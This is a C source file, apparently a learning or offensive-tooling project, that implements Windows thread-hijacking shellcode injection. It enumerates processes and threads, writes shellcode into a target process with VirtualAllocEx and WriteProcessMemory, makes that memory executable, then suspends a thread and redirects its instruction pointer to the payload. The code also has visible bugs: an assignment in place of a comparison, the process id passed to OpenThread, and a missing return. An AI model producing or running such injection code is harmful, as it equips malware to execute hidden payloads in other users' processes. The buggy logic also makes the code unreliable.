#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>

DWORD GetPidByName (LPCWSTR wszProcessName) {
    
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to get handle for snapshot\nError: %lu",GetLastError());
        return 0;
    }

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hSnap, &pe32)) {
        printf("[-] Process read failed\nError: %lu\n",GetLastError());
        CloseHandle(hSnap);
        return 0;
    }

    DWORD dwPid = 0;

    do {

        if (_wcsicmp(pe32.szExeFile, wszProcessName) == 0) {
            dwPid = pe32.th32ProcessID;
            break;
        }
        
    } while(Process32NextW(hSnap, &pe32));

    if (dwPid == NULL) {
        printf("[!] Failed to fid the process\n");
    }

    printf("[+] Process found Pid: %lu\n", dwPid);
    CloseHandle(hSnap);
    return dwPid;

}


DWORD GetThreadByPid(DWORD dwPid) {

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to ake snapshot of Thread\nError: %lu", GetLastError());
        return 0;
    }

    THREADENTRY32 te32 = { 0 };
    te32.dwSize = sizeof(THREADENTRY32);

    DWORD dwTid = 0;

    if(!Thread32First(hSnap, &te32)) {
        printf("[-] Failed reading threads!\nError: %lu", GetLastError());
        CloseHandle(hSnap);
        return 0;
    }

    do {

        if (te32.th32OwnerProcessID = dwPid) {
            dwTid = te32.th32ThreadID;
            break;
        }
    } while (Thread32Next(hSnap, &te32));

    if (dwTid == NULL) {
        printf("[-] Thread not found!\n");
    }
    printf("[+] Found thread Pid: %lu\n",dwTid);

    CloseHandle(hSnap);
    return dwTid;

}

BOOL HijackThread(DWORD dwPid, BYTE* pShellcode, SIZE_T sShellcode) {
    
    HANDLE hProcess = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, dwPid);
    if (!hProcess) {
        printf("[-] Openiing process failed\nError: %lu\n", GetLastError());
        return FALSE;
    }

    LPVOID lpRemoteAddr = VirtualAllocEx(hProcess, NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!lpRemoteAddr) {
        printf("[-] VirtualAllocEx faied.\\nError: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Memmory Allocated at %p\n", lpRemoteAddr);

    SIZE_T sBytesWritten = 0;

    if (!WriteProcessMemory(hProcess, lpRemoteAddr, pShellcode, sShellcode, &sBytesWritten)) {
        printf("[-] Failed to write in process memory\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Bytes written: %zu\n", sBytesWritten);

    DWORD dwOldProtect = 0;
    if (!VirtualProtectEx(hProcess, lpRemoteAddr, sShellcode, PAGE_EXECUTE_READ, &dwOldProtect)) {
        printf("[-] RW -> RX Flip stage failed\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Flipped permission fom RW -> RX\n");

    DWORD dwTid = GetThreadByPid(dwPid);
    if (dwTid == 0) {
        printf("[-] Failed to get Thread id.");
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    HANDLE hThread = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, dwPid);
    if(hThread == NULL) {
        printf("[-] Opening Thread failed\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread opened. Handle: %p\n", hThread);

    DWORD dwPrevCount = SuspendThread(hThread);
    if (dwPrevCount == (DWORD)-1) {
        printf("[-] Thread suspned failed\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);

        return FALSE;
    }

    printf("[+] Thread suspended!\n[+] Previous Count: %lu\n",dwPrevCount);

    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;

    if (!GetThreadContext(hThread, &ctx)) {
        printf("[-] Failed to capture Thread context\nError: %lu\n", GetLastError());
        ResumeThread(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);
        return FALSE;
    }

    printf("[+] Capture of CONTEXT succedded!\n");

    printf("    RIP: 0x%016llX (Where Thread was executing)",ctx.Rip);
    printf("    RSP: 0x%016llX (Top of the thread stack)", ctx.Rsp);
    printf("    RAX: 0x%016llX (Reeturn Value syscall)", ctx.Rax);

    DWORD64 qwOldRip = ctx.Rip;

    //*---- Allign RSP to 16 bytes then substract 8 ---*//
    
    ctx.Rsp &= ~0xF;
    ctx.Rsp -= 8;

    printf("[!] Moved down RIP by one plat to make top empty!");

    //Write OldRip to current RIP
    // So when thread resumes it will see our work instead of actuall one
    //But the previous work is in RSP so after RIP completes RSP comes up and becomes RIP 
    // So after shell code execution Thread does its originial work as ususal

    if(!WriteProcessMemory(hProcess, (LPVOID)ctx.Rsp, &qwOldRip, sizeof(DWORD64), NULL)) {
        printf("[-] Failed to write return address: %lu\n", GetLastError());
        ResumeThread(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);
        return FALSE;
    }

    ctx.Rip = (DWORD64)lpRemoteAddr;

    if(!SetThreadContext(hThread, &ctx)) {
        printf("[-] Context modification failed\nrror: %lu", GetLastError());
        ResumeThread(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);
        return FALSE;
    }
    
    printf("[+] Memory & Context manupulation succeded!\n");

    ResumeThread(hThread);
    printf("[+] Thread resumed!\n");

    Sleep(2000);

    






}